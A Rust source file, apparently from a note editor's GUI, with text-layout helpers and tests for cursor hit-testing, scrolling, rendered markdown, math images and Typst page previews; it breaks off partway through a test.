fn printed_line(text: String) -> markdown::Line {
    let style = markdown::Style {
        tone: Tone::Quote,
        bold: false,
        italic: false,
    };
    markdown::Line {
        spans: vec![markdown::Span {
            range: 0..text.len(),
            style,
        }],
        text,
        kind: LineKind::Printed,
        map: None,
        code: Vec::new(),
        labels: Vec::new(),
        struck: Vec::new(),
        checkbox: None,
        embeds: Vec::new(),
    }
}

/// Returns a row for a picture from code output, not part of the note.
fn picture_line(piece: Typeset) -> markdown::Line {
    markdown::Line {
        kind: LineKind::Picture { collapsed: 0 },
        embeds: vec![markdown::Embed {
            piece,
            source: 0..0,
            shown: Some(0..1),
        }],
        ..room_line()
    }
}

/// Converts laid-out texts and their positions into text blocks to draw.
fn placed_text(texts: &[(Buffer, Placed)], color: Rgba) -> Vec<TextBlock<'_>> {
    let mut blocks = Vec::with_capacity(texts.len());
    for (buffer, placed) in texts {
        blocks.push(TextBlock {
            buffer,
            x: placed.x,
            y: placed.y,
            clip: placed.clip,
            color,
        });
    }
    blocks
}

/// The position of a box overlay, for the content inside it.
struct BoxFrame {
    left: f32,
    width: f32,
    inner: f32,
    row: f32,
    text_left: f32,
    clip: [f32; 4],
    content_top: f32,
    metrics: Metrics,
}

#[derive(Clone, Copy)]
struct Caret {
    x: f32,
    top: f32,
    height: f32,
    /// Distance from the top of the text to the baseline of the row text.
    baseline: f32,
    /// Width of the character under the cursor, if there is one.
    glyph_width: Option<f32>,
}

fn to_color(c: Rgba) -> glyphon::Color {
    glyphon::Color::rgba(c.0, c.1, c.2, c.3)
}

/// Returns the message to show while a Typst package is fetched.
fn fetching(package: &str) -> String {
    format!("folio fetches {package}\u{2026}")
}

/// Returns a line of a Typst note as written, with headings marked.
fn typst_line(source: &str) -> markdown::Line {
    let level = source.chars().take_while(|&c| c == '=').count();
    let heading = (1..=6).contains(&level) && source[level..].starts_with(' ');
    let style = markdown::Style {
        tone: if heading { Tone::Heading } else { Tone::Text },
        bold: heading,
        italic: false,
    };
    markdown::Line {
        text: source.to_owned(),
        spans: vec![markdown::Span {
            range: 0..source.len(),
            style,
        }],
        kind: if heading {
            LineKind::Heading(level as u8)
        } else {
            LineKind::Text
        },
        map: None,
        code: Vec::new(),
        labels: Vec::new(),
        struck: Vec::new(),
        checkbox: None,
        embeds: Vec::new(),
    }
}

/// Returns one line of text with coloured spans. Later spans override earlier
/// spans.
fn styled_line(text: String, attrs: &Attrs, spans: &[(Range<usize>, Rgba)]) -> BufferLine {
    let mut styles = AttrsList::new(attrs);
    for (range, color) in spans {
        if range.start < range.end && range.end <= text.len() {
            styles.add_span(range.clone(), &attrs.clone().color(to_color(*color)));
        }
    }
    BufferLine::new(text, LineEnding::Lf, styles, Shaping::Advanced)
}

/// Sets each icon in `line` in the icon typeface, two cells wide at 1.5 times
/// the text size. Without this, fallback can pick a wrong glyph from another
/// typeface.
fn pictures_in(line: &mut BufferLine, family: &'static str, metrics: Metrics) {
    let places: Vec<(usize, usize)> = (line.text().char_indices())
        .filter(|(_, c)| is_icon(*c))
        .map(|(at, c)| (at, c.len_utf8()))
        .collect();
    if places.is_empty() {
        return;
    }
    let mut styles = line.attrs_list().clone();
    let larger = Metrics::new(metrics.font_size * 1.5, metrics.line_height);
    for (at, len) in places {
        let as_it_is = AttrsOwned::new(&styles.get_span(at));
        let picture = as_it_is
            .as_attrs()
            .family(Family::Name(family))
            .metrics(larger);
        styles.add_span(at..at + len, &picture);
    }
    line.set_attrs_list(styles);
}

/// Replaces the lines of `buffer` and lays them out on the interface grid.
/// Every character is a whole number of pixels wide, and a glyph from another
/// typeface fills one or two cells.
fn set_lines(
    buffer: &mut Buffer,
    fonts: &mut FontSystem,
    metrics: Metrics,
    width: Option<f32>,
    wrap: Wrap,
    mut lines: Vec<BufferLine>,
) {
    let cell = (ADVANCE_EM * metrics.font_size).round().max(1.0);
    buffer.set_monospace_width(Some(cell));
    if let Some(family) = icon_font() {
        for line in &mut lines {
            pictures_in(line, family, metrics);
        }
    }
    lay_lines(buffer, fonts, metrics, width, wrap, lines);
}

/// Replaces the lines of `buffer` with note text and lays them out in the note
/// typeface, in several sizes.
fn set_body_lines(
    buffer: &mut Buffer,
    fonts: &mut FontSystem,
    metrics: Metrics,
    width: Option<f32>,
    wrap: Wrap,
    lines: Vec<BufferLine>,
) {
    buffer.set_monospace_width(None);
    lay_lines(buffer, fonts, metrics, width, wrap, lines);
}

fn lay_lines(
    buffer: &mut Buffer,
    fonts: &mut FontSystem,
    metrics: Metrics,
    width: Option<f32>,
    wrap: Wrap,
    lines: Vec<BufferLine>,
) {
    // Hints put letters on whole pixels: between pixels, letters look soft.
    buffer.set_hinting(Hinting::Enabled);
    buffer.lines.clear();
    buffer.set_metrics(metrics);
    buffer.set_wrap(wrap);
    buffer.set_tab_width(4);
    buffer.set_size(width, None);
    buffer.shape_until_scroll(fonts, false);
    buffer.lines = lines;
    for line in 0..buffer.lines.len() {
        buffer.line_layout(fonts, line);
    }
    buffer.set_redraw(true);
}

/// Returns the left edge and the width of the byte range `bytes` in a one-line
/// buffer.
fn span_extent(buffer: &Buffer, bytes: Range<usize>) -> Option<(f32, f32)> {
    let run = buffer.layout_runs().next()?;
    let mut glyphs = run
        .glyphs
        .iter()
        .filter(|g| g.start >= bytes.start && g.end <= bytes.end);
    let first = glyphs.next()?;
    let (left, right) = glyphs.fold((first.x, first.x + first.w), |(l, r), g| {
        (l.min(g.x), r.max(g.x + g.w))
    });
    Some((left, right - left))
}

/// Returns the x position of `byte` and the top of its row in a laid-out line.
/// Past the end, returns the end of the last row.
fn place_in(buffer: &Buffer, byte: usize) -> Option<(f32, f32)> {
    let mut end = None;
    for run in buffer.layout_runs() {
        if let Some(glyph) = run.glyphs.iter().find(|glyph| glyph.start >= byte) {
            return Some((glyph.x, run.line_top));
        }
        end = Some((run.line_w, run.line_top));
    }
    end
}

/// Returns the byte offset of character position `chars` in `text`.
fn char_to_byte(text: &str, chars: usize) -> usize {
    text.char_indices()
        .nth(chars)
        .map_or(text.len(), |(byte, _)| byte)
}

/// Returns the byte offset within line `line` of character column `col`.
fn byte_offset(rope: &Rope, line: usize, col: usize) -> usize {
    let start = line_start(rope, line);
    let end = (start + col).min(line_end(rope, line));
    rope.slice(start..end).len_bytes()
}

#[cfg(test)]
mod tests {
    use std::sync::Arc;

    use folio_core::NoteDoc;

    use super::*;

    static NO_OVERLAY: Overlay = Overlay::None;

    /// Loads only the bundled fonts, for the same layout on every device.
    fn fonts() -> FontSystem {
        let mut db = glyphon::fontdb::Database::new();
        for face in betamax_fonts::ALL {
            db.load_font_data(face.to_vec());
        }
        FontSystem::new_with_locale_and_db("en-US".to_owned(), db)
    }

    fn editor_with(text: &str) -> Editor {
        Editor::new(
            Arc::new(NoteDoc::with_text(text, "test")),
            "test",
            Keymap::Modal,
        )
    }

    /// Returns an editor with 60 lines. Every fifth line wraps in a narrow
    /// window.
    fn editor() -> Editor {
        let text: Vec<String> = (1..=60)
            .map(|i| {
                if i % 5 == 0 {
                    format!("line {i} ") + &"wraps around the edge of the column ".repeat(6)
                } else {
                    format!("line {i} has some words in it")
                }
            })
            .collect();
        editor_with(&text.join("\n"))
    }

    fn view<'a>(editor: &'a mut Editor, scroll_top: &'a mut usize, rendered: bool) -> View<'a> {
        View {
            tabs: vec!["a".to_owned()],
            active: 0,
            path: "a.md",
            editor,
            scroll_top,
            labels: &[],
            outline: &[],
            overlay: &NO_OVERLAY,
            panel: None,
            rendered,
            typst_math: false,
            preview: true,
            numbers: Numbers::Off,
            running: None,
            spelling: None,
            completion: None,
            agent: None,
            terminal: None,
            theme: Box::leak(Box::default()),
            others: Vec::new(),
            problems: &[],
            problem: None,
            outputs: &[],
            outputs_version: 0,
            in_output: false,
            font: "",
            font_size: 15.0,
            connected: true,
            unsaved: false,
            smooth: true,
            other: None,
        }
    }

    fn window(fonts: &mut FontSystem, width: u32, height: u32, scale: f32) -> Ui {
        Ui::new(fonts, Renderer::new(None, || {}), width, height, scale)
    }

    fn cursor_point(ui: &Ui, editor: &Editor) -> (f32, f32) {
        let (line, col) = editor.line_col();
        let byte = byte_offset(editor.rope(), line, col);
        let caret = ui
            .caret(line - ui.pane.top_line, byte)
            .expect("cursor is on screen");
        (
            ui.pane.body_left + caret.x + 1.0,
            ui.text_top() + caret.top + caret.height / 2.0,
        )
    }

    #[test]
    fn a_click_lands_on_the_character_under_it() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 700, 480, 1.0);

        for (keys, scale) in [
            ("", 1.0),
            ("32G", 1.0),
            ("w", 1.0),
            ("$", 1.0),
            ("3k0", 1.0),
            ("35G$", 2.0),
            ("b", 2.0),
        ] {
            ui.resize(700, 480, scale);
            editor.feed(keys);
            ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
            let (x, y) = cursor_point(&ui, &editor);
            assert_eq!(
                ui.hit(x, y, editor.rope()),
                Some(Target::Text(editor.cursor())),
                "after {keys:?} at {scale}x"
            );
        }
        assert!(top > 0, "the test must have scrolled");

        assert_eq!(ui.hit(10.0, 479.0, editor.rope()), None);
    }

    #[test]
    fn the_cursor_is_always_laid_out_on_screen() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 520, 400, 1.0);

        for keys in [
            "G",
            "gg",
            "30G",
            "10j",
            "40k",
            "G$",
            "ggVG",
            "<Esc>:25<CR>",
            "/line 4<CR>",
            "nnn",
        ] {
            editor.feed(keys);
            ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
            let (_, y) = cursor_point(&ui, &editor);
            assert!(
                y > ui.body_top && y < ui.body_top + ui.body_height,
                "after {keys:?}: cursor at y={y}"
            );
        }
    }

    #[test]
    fn scrolling_takes_the_cursor_along_and_stays_scrolled() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 520, 400, 1.0);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!((top, editor.line_col().0), (0, 0));

        // The wheel scrolls by rows of text, not note lines: a wrapped line is
        // several rows.
        ui.scroll_lines(&mut fonts, &mut view(&mut editor, &mut top, true), 12);
        let after = top;
        assert!((4..12).contains(&after), "top is {after}");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(top, after, "and stays there");
        assert!(
            (after..after + 3).contains(&editor.line_col().0),
            "the cursor moved down to stay visible"
        );
        let (_, y) = cursor_point(&ui, &editor);
        assert!(y > ui.body_top && y < ui.body_top + ui.body_height);

        editor.feed("8j");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        ui.scroll_lines(&mut fonts, &mut view(&mut editor, &mut top, true), -40);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!((top, ui.pane.lift), (0, 0.0));
        assert!(editor.line_col().0 < 20, "the cursor came up with the view");

        ui.scroll_lines(&mut fonts, &mut view(&mut editor, &mut top, true), -5);
        assert_eq!(top, 0);
        ui.scroll_lines(&mut fonts, &mut view(&mut editor, &mut top, true), 1000);
        assert_eq!((top, ui.pane.lift), (59, 0.0));
    }

    #[test]
    fn the_view_moves_only_as_far_as_the_cursor_needs() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 520, 400, 1.0);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));

        let mut partly = false;
        for _ in 0..30 {
            editor.feed("j");
            ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
            let (line, col) = editor.line_col();
            let byte = byte_offset(editor.rope(), line, col);
            let caret = ui.caret(ui.row_of(line).unwrap(), byte).unwrap();
            let foot = caret.top + caret.height - ui.pane.lift;
            assert!(foot <= ui.body_height + 0.5, "line {line}: {foot}");
            if top > 0 {
                assert!(
                    foot > ui.body_height - ui.line_px(),
                    "line {line}: the view went further than it had to"
                );
            }
            partly |= ui.pane.lift > 0.0;
        }
        assert!(top > 0 && partly, "a line was left partly in view");

        for _ in 0..30 {
            editor.feed("k");
            ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
            let (line, col) = editor.line_col();
            let byte = byte_offset(editor.rope(), line, col);
            let caret = ui.caret(ui.row_of(line).unwrap(), byte).unwrap();
            assert!(caret.top >= ui.pane.lift - 0.5, "line {line}");
        }
        assert_eq!((top, ui.pane.lift), (0, 0.0));
    }

    #[test]
    fn a_window_glides_to_where_the_view_is_going() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 520, 400, 1.0);
        ui.set_animated(true);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(!ui.is_gliding());

        let frames = |ui: &mut Ui, fonts: &mut FontSystem, editor: &mut Editor, top: &mut usize| {
            let mut places = Vec::new();
            for _ in 0..4000 {
                ui.layout(fonts, &mut view(editor, top, true));
                places.push((*top, ui.pane.lift));
                if !ui.is_gliding() {
                    break;
                }
            }
            places
        };

        ui.scroll_lines(&mut fonts, &mut view(&mut editor, &mut top, true), 9);
        assert!(ui.is_gliding() && top == 0, "nothing has moved yet");
        let places = frames(&mut ui, &mut fonts, &mut editor, &mut top);
        assert!(places.len() > 3, "it took {} frames", places.len());
        assert!(places.windows(2).all(|pair| pair[0] <= pair[1]));
        assert!(!ui.is_gliding() && top > 2);
        let (_, y) = cursor_point(&ui, &editor);
        assert!(y > ui.body_top && y < ui.body_top + ui.body_height);
        let rested = (top, ui.pane.lift);

        editor.feed("12j");
        let places = frames(&mut ui, &mut fonts, &mut editor, &mut top);
        assert!(places.len() > 3 && places[0] > rested);
        let (_, y) = cursor_point(&ui, &editor);
        assert!(y > ui.body_top && y < ui.body_top + ui.body_height);
        editor.feed("G");
        let places = frames(&mut ui, &mut fonts, &mut editor, &mut top);
        assert_eq!(places.len(), 1, "gone to at once");
        editor.feed("gg");
        let places = frames(&mut ui, &mut fonts, &mut editor, &mut top);
        assert_eq!(places, [(0, 0.0)]);

        editor.feed("G");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let mut jumps = view(&mut editor, &mut top, true);
        jumps.smooth = false;
        ui.scroll_lines(&mut fonts, &mut jumps, -6);
        assert!(!ui.is_gliding());
    }

    #[test]
    fn view_commands_move_the_view_around_the_cursor() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        editor.feed("30G");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));

        ui.scroll(Scroll::Top);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(top, 29, "zt puts the cursor's line first");

        ui.scroll(Scroll::Center);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(
            (20..29).contains(&top),
            "zz puts it mid-screen, got top={top}"
        );

        ui.scroll(Scroll::Lines(3));
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!((23..32).contains(&top));
        assert_eq!(
            editor.line_col().0,
            29,
            "Ctrl-E leaves the cursor where it is while it stays visible"
        );
    }

    #[test]
    fn rendered_lines_hide_their_markup_except_where_the_cursor_is() {
        let mut fonts = fonts();
        let mut editor = editor_with("# Title\n\nsome **bold** text\n- [ ] a task\n- [x] done\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));

        let shown: Vec<&str> = ui
            .pane
            .lines
            .iter()
            .map(|line| line.text.as_str())
            .collect();
        assert_eq!(shown[0], "# Title", "the cursor's line is shown as source");
        assert_eq!(shown[2], "some bold text");
        assert_eq!(shown[3], "   a task");

        editor.feed("2j");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let shown: Vec<&str> = ui
            .pane
            .lines
            .iter()
            .map(|line| line.text.as_str())
            .collect();
        assert_eq!((shown[0], shown[2]), ("Title", "some **bold** text"));

        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, false));
        assert!(ui.pane.lines.iter().all(|line| line.map.is_none()));
    }

    #[test]
    fn clicks_on_rendered_text_find_the_source_and_checkboxes() {
        let mut fonts = fonts();
        let text = "top\n\nsome **bold** text\n- [ ] a task\n";
        let mut editor = editor_with(text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));

        let point = |ui: &Ui, row: usize, column: usize| {
            let run = ui
                .pane
                .body
                .layout_runs()
                .find(|run| run.line_i == row)
                .unwrap();
            let glyph = &run.glyphs[column];
            // The right half of a character belongs to the next gap, so the
            // point is just inside the left edge.
            (
                ui.pane.body_left + glyph.x + 1.0,
                ui.body_top + run.line_top + run.line_height / 2.0,
            )
        };

        // The "b" of bold is the sixth character shown and the eighth in the
        // source.
        let (x, y) = point(&ui, 2, 5);
        let line_start = text.find("some").unwrap();
        assert_eq!(
            ui.hit(x, y, editor.rope()),
            Some(Target::Text(line_start + 7))
        );

        let (x, y) = point(&ui, 3, 0);
        assert_eq!(
            ui.hit(x, y, editor.rope()),
            Some(Target::Checkbox(text.find("- [ ]").unwrap()))
        );
        let (x, y) = point(&ui, 3, 5);
        assert!(matches!(ui.hit(x, y, editor.rope()), Some(Target::Text(_))));
    }

    fn view_of<'a>(path: &'a str, editor: &'a mut Editor, scroll_top: &'a mut usize) -> View<'a> {
        View {
            path,
            ..view(editor, scroll_top, true)
        }
    }

    #[test]
    fn math_is_shown_as_pictures_on_the_text() {
        let mut fonts = fonts();
        let text = "top\n\nso $x^2$ and $\\frac{a}{b}$ here\n\n$$\nE = mc^2\n$$\nend\n";
        let mut editor = editor_with(text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);

        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.images.is_empty());
        assert_eq!(ui.pane.lines[2].text, "so $x^2$ and $\\frac{a}{b}$ here");

        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(ui.images.len(), 3, "two in the line and the block");
        assert!(
            ui.pane.lines[2].text.starts_with("so \u{a0}"),
            "room is left where the math was: {:?}",
            ui.pane.lines[2].text
        );
        assert_eq!(ui.pane.lines[4].kind, LineKind::Picture { collapsed: 2 });

        let height = |row: usize| {
            ui.pane
                .body
                .layout_runs()
                .find(|run| run.line_i == row)
                .unwrap()
                .line_height
        };
        assert!(height(2) > height(0), "{} > {}", height(2), height(0));
        assert_eq!(height(7), height(0));

        let row = ui
            .pane
            .body
            .layout_runs()
            .find(|run| run.line_i == 2)
            .unwrap();
        let (line_top, line_bottom) = (
            ui.body_top + row.line_top,
            ui.body_top + row.line_top + row.line_height,
        );
        for image in &ui.images[..2] {
            assert!(
                image.y >= line_top - 0.5
                    && image.y + image.picture.height as f32 <= line_bottom + 0.5
            );
        }
        assert!(ui.images[0].x < ui.images[1].x);
        let block = &ui.images[2];
        let middle = block.x + block.picture.width as f32 / 2.0;
        assert!((middle - (ui.pane.body_left + ui.pane.text_width / 2.0)).abs() <= 1.0);
        assert!(block.y >= line_bottom);

        let first = &ui.images[0];
        let at = (first.x + 2.0, first.y + first.picture.height as f32 / 2.0);
        let dollar = text.find('$').unwrap();
        assert_eq!(
            ui.hit(at.0, at.1, editor.rope()),
            Some(Target::Text(dollar))
        );

        let below = |ui: &Ui| {
            ui.pane
                .body
                .layout_runs()
                .find(|run| run.line_i == 3)
                .unwrap()
                .line_top
        };
        let before = below(&ui);
        editor.feed("2jf$l");
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(ui.pane.lines[2].text, "so $x^2$ and $\\frac{a}{b}$ here");
        let room = ui
            .pane
            .room
            .as_ref()
            .expect("room under the line being edited");
        assert_eq!(room.row, 3);
        assert_eq!(
            ui.images.len(),
            2,
            "the picture of the piece, and the block further down"
        );
        let preview = ui.images.last().unwrap();
        let row = ui
            .pane
            .body
            .layout_runs()
            .find(|run| run.line_i == 3)
            .unwrap();
        let (row_top, row_bottom) = (
            ui.body_top + row.line_top,
            ui.body_top + row.line_top + row.line_height,
        );
        assert!(preview.y >= row_top && preview.y + preview.picture.height as f32 <= row_bottom);
        assert_eq!(ui.line_of(4), Some(3));
        assert_eq!(ui.row_of(3), Some(4));
        let after = ui
            .pane
            .body
            .layout_runs()
            .find(|run| run.line_i == 4)
            .unwrap()
            .line_top;
        assert!(after >= row.line_top + row.line_height - 0.5 && after > before);
        let click = ui.hit(preview.x + 2.0, preview.y + 2.0, editor.rope());
        assert_eq!(click, Some(Target::Text(text.find("so").unwrap())));

        editor.feed("0");
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.pane.room.is_none());
        assert!(below(&ui) <= before, "what was moved down is back up");

        let mut broken = editor_with("see $x^$ here\n\nend\n");
        broken.feed("f$");
        let mut top = 0;
        ui.layout_complete(&mut fonts, &mut view(&mut broken, &mut top, true));
        assert!(ui.images.is_empty());
        let room = ui.pane.room.as_ref().expect("room for the reason");
        assert!(
            room.picture.is_none() && room.message.is_some(),
            "the reason is shown"
        );
    }

    #[test]
    fn a_note_can_write_its_math_as_typst() {
        let mut fonts = fonts();
        let mut editor = editor_with("top\n\nthe sum $sum_(i=1)^n i$ grows\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);

        // The same math is a run of letters in LaTeX and a sum with limits in
        // Typst.
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        let as_latex = ui.images.first().map(|image| image.picture.clone());

        let mut typst = View {
            typst_math: true,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut typst);
        assert_eq!(ui.images.len(), 1);
        assert_ne!(Some(&*ui.images[0].picture), as_latex.as_deref());
    }

    #[test]
    fn a_window_too_small_for_its_pages_is_still_laid_out() {
        let mut fonts = fonts();
        let mut editor = editor_with("= Title\n\nHello there.\n#pagebreak()\nSecond page.\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 1200, 600, 1.0);
        editor.feed("2j");
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        let preview = ui.renderer.preview("paper.typ").expect("compiled");
        assert!(preview.cursor.is_some() && ui.preview_width > 0.0);
        for width in [1200, 520, 200, 1] {
            for height in (1..=140).rev() {
                ui.resize(width, height, 1.0);
                editor.feed(if height % 2 == 0 { "G" } else { "gg2j" });
                ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
                ui.hit_text(width as f32 / 2.0, height as f32 / 2.0, editor.rope());
            }
        }
        let (mut note, mut top) = (super::tests::editor(), 0);
        for width in [1200, 200, 1] {
            for height in (1..=140).rev() {
                ui.resize(width, height, 1.0);
                note.feed(if height % 2 == 0 { "G" } else { "gg" });
                ui.layout_complete(&mut fonts, &mut view(&mut note, &mut top, true));
                ui.hit_text(width as f32 / 2.0, height as f32 / 2.0, note.rope());
            }
        }
    }

    #[test]
    fn a_typst_note_has_its_pages_beside_it() {
        let mut fonts = fonts();
        let mut editor = editor_with("= Title\n\nHello there.\n#pagebreak()\nSecond page.\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 1200, 600, 1.0);
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));

        assert_eq!((ui.preview_left, ui.preview_width), (600.0, 600.0));
        assert!(ui.pane.body_left + ui.pane.text_width <= ui.preview_left);
        assert_eq!(
            ui.pane.lines[0].text, "= Title",
            "a Typst note is shown as written"
        );
        let pages: Vec<&Image> = ui
            .images
            .iter()
            .filter(|image| image.x >= ui.preview_left)
            .collect();
        assert!(!pages.is_empty(), "the first page is drawn");
        assert_eq!(
            pages[0].picture.width, 568,
            "as wide as the pane, less its margins"
        );
        assert!(ui.over_preview(900.0) && !ui.over_preview(300.0));
        assert!(
            matches!(
                ui.hit(900.0, 300.0, editor.rope()),
                Some(Target::Page(0, ..))
            ),
            "the pages are not the text"
        );

        assert_eq!(ui.preview_scroll, 0.0);
        editor.feed("G");
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        assert!(
            ui.preview_scroll > 400.0,
            "scrolled to {}",
            ui.preview_scroll
        );

        ui.scroll_preview(-1000.0);
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        assert_eq!(ui.preview_scroll, 0.0);

        editor.feed("o#nothing<Esc>");
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        assert_eq!(ui.float_text.len(), 1);
        assert!(ui.images.iter().any(|image| image.x >= ui.preview_left));

        let mut alone = View {
            preview: false,
            ..view_of("paper.typ", &mut editor, &mut top)
        };
        ui.layout_complete(&mut fonts, &mut alone);
        assert_eq!(ui.preview_width, 0.0);
        assert!(ui.images.is_empty());
        ui.resize(400, 600, 1.0);
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        assert_eq!(ui.preview_width, 0.0);
    }

    #[test]
    fn a_package_on_its_way_is_said_to_be_and_is_not_a_mistake() {
        use std::sync::{Mutex, mpsc::channel};

        // The fake registry blocks each fetch until `open` is dropped, and
        // returns `NotFound` without network access.
        let kept = std::env::temp_dir().join(format!("folio-gui-packages-{}", std::process::id()));
        let (open, gate) = channel::<()>();
        let gate = Mutex::new(gate);
        let packages = folio_typst::Packages::fetched_by(&kept, move |_| {
            let _ = gate.lock().unwrap().recv();
            Err(std::io::ErrorKind::NotFound.into())
        });
        let mut fonts = fonts();
        let renderer = Renderer::with_packages(None, packages, || {});
        let mut ui = Ui::new(&mut fonts, renderer, 1200, 600, 1.0);
        ui.set_fetching(true);
        let import = "#import \"@preview/hello:0.1.0\": greeting\n#greeting\n";
        let waiting = "folio fetches @preview/hello:0.1.0\u{2026}";
        // The compiler runs on another thread, so the test lays out frames
        // until the expected one appears.
        let deadline = Instant::now() + Duration::from_secs(120);
        let patience = |what: &str| {
            assert!(Instant::now() < deadline, "{what} never said so");
            std::thread::sleep(Duration::from_millis(5));
        };
        let floating = |ui: &Ui| -> Vec<String> {
            let texts = ui.float_text.iter();
            texts
                .map(|(buffer, _)| buffer.lines[0].text().to_owned())
                .collect()
        };

        let (mut paper, mut top) = (editor_with(import), 0);
        while !floating(&ui).iter().any(|text| text == waiting) {
            patience("the pane");
            ui.layout(&mut fonts, &mut view_of("paper.typ", &mut paper, &mut top));
        }
        assert_eq!(floating(&ui), [waiting]);
        let preview = ui.renderer.preview("paper.typ").expect("compiled");
        assert!(preview.problems.is_empty(), "{:?}", preview.problems);

        let mut note = editor_with(&format!("top\n\n```typst\n{import}```\n\nend\n"));
        note.feed("3j");
        let said = |ui: &Ui| {
            let room = ui.pane.room.as_ref()?;
            let (buffer, _) = room.message.as_ref()?;
            Some(buffer.lines[0].text().to_owned())
        };
        while said(&ui).is_none() {
            patience("the block");
            ui.layout(&mut fonts, &mut view(&mut note, &mut top, true));
        }
        assert_eq!(said(&ui).as_deref(), Some(waiting));
        let status = ui.status_right.lines[0].text().to_owned();
        assert!(
            status.contains("fetching @preview/hello:0.1.0\u{2026}"),
            "{status}"
        );

        drop(open);
        ui.layout_complete(&mut fonts, &mut view(&mut note, &mut top, true));
        std::fs::remove_dir_all(&kept).ok();
        assert!(!ui.status_right.lines[0].text().contains("fetching"));
        let why = said(&ui).expect("why not");
        assert!(why.contains("package not found"), "{why}");
    }

    #[test]
    fn a_click_on_a_page_leads_to_where_what_is_there_was_written() {
        let mut fonts = fonts();
        let text = "= Title\n\nHello there.\n#pagebreak()\nSecond page.\n";
        let mut editor = editor_with(text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 1200, 600, 1.0);
        let wait = Duration::from_secs(60);
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        let shown = |ui: &Ui, page: usize| {
            let mut places = ui.preview_places.iter();
            let place = places.find(|place| place.page == page);
            *place.expect("the page is in view")
        };

        let first = shown(&ui, 0);
        let per_pt = first.pixels_per_pt;
        assert!((per_pt - 568.0 / 595.276).abs() < 1e-3, "{per_pt}");
        let on_page = |ui: &Ui, editor: &Editor, x: f32, y: f32| match ui.hit(x, y, editor.rope()) {
            Some(Target::Page(page, across, down)) => (page, across, down),
            other => panic!("{other:?} is not a place on a page"),
        };
        let (page, across, down) = on_page(&ui, &editor, first.x + 100.0, first.y + 50.0);
        assert_eq!(page, 0);
        assert!((across as f32 / 1000.0 - 100.0 / per_pt).abs() < 0.01);
        assert!((down as f32 / 1000.0 - 50.0 / per_pt).abs() < 0.01);
        assert_eq!(ui.hit(first.x - 4.0, first.y + 50.0, editor.rope()), None);
        assert!(matches!(
            ui.hit(ui.pane.body_left + 30.0, ui.body_top + 8.0, editor.rope()),
            Some(Target::Text(_))
        ));

        let place_of = |ui: &mut Ui, fonts: &mut FontSystem, editor: &mut Editor, keys: &str| {
            let mut top = 0;
            editor.feed(keys);
            ui.layout_complete(fonts, &mut view_of("paper.typ", editor, &mut top));
            let preview = ui.renderer.preview("paper.typ").expect("compiled");
            preview.cursor.expect("the cursor's text is on a page")
        };
        let hello = place_of(&mut ui, &mut fonts, &mut editor, "2j");
        let second = place_of(&mut ui, &mut fonts, &mut editor, "G");
        assert_eq!((hello.page, second.page), (0, 1));
        place_of(&mut ui, &mut fonts, &mut editor, "ggw");
        assert_eq!((editor.cursor(), ui.preview_scroll), (2, 0.0));
        assert_eq!(ui.take_written(), None, "nothing has been asked");

        let first = shown(&ui, 0);
        let (x, y) = (
            first.x + (hello.x_pt + 0.5) * per_pt,
            first.y + (hello.y_pt - 2.0) * per_pt,
        );
        let (page, across, down) = on_page(&ui, &editor, x, y);
        ui.find_written(page, across, down);
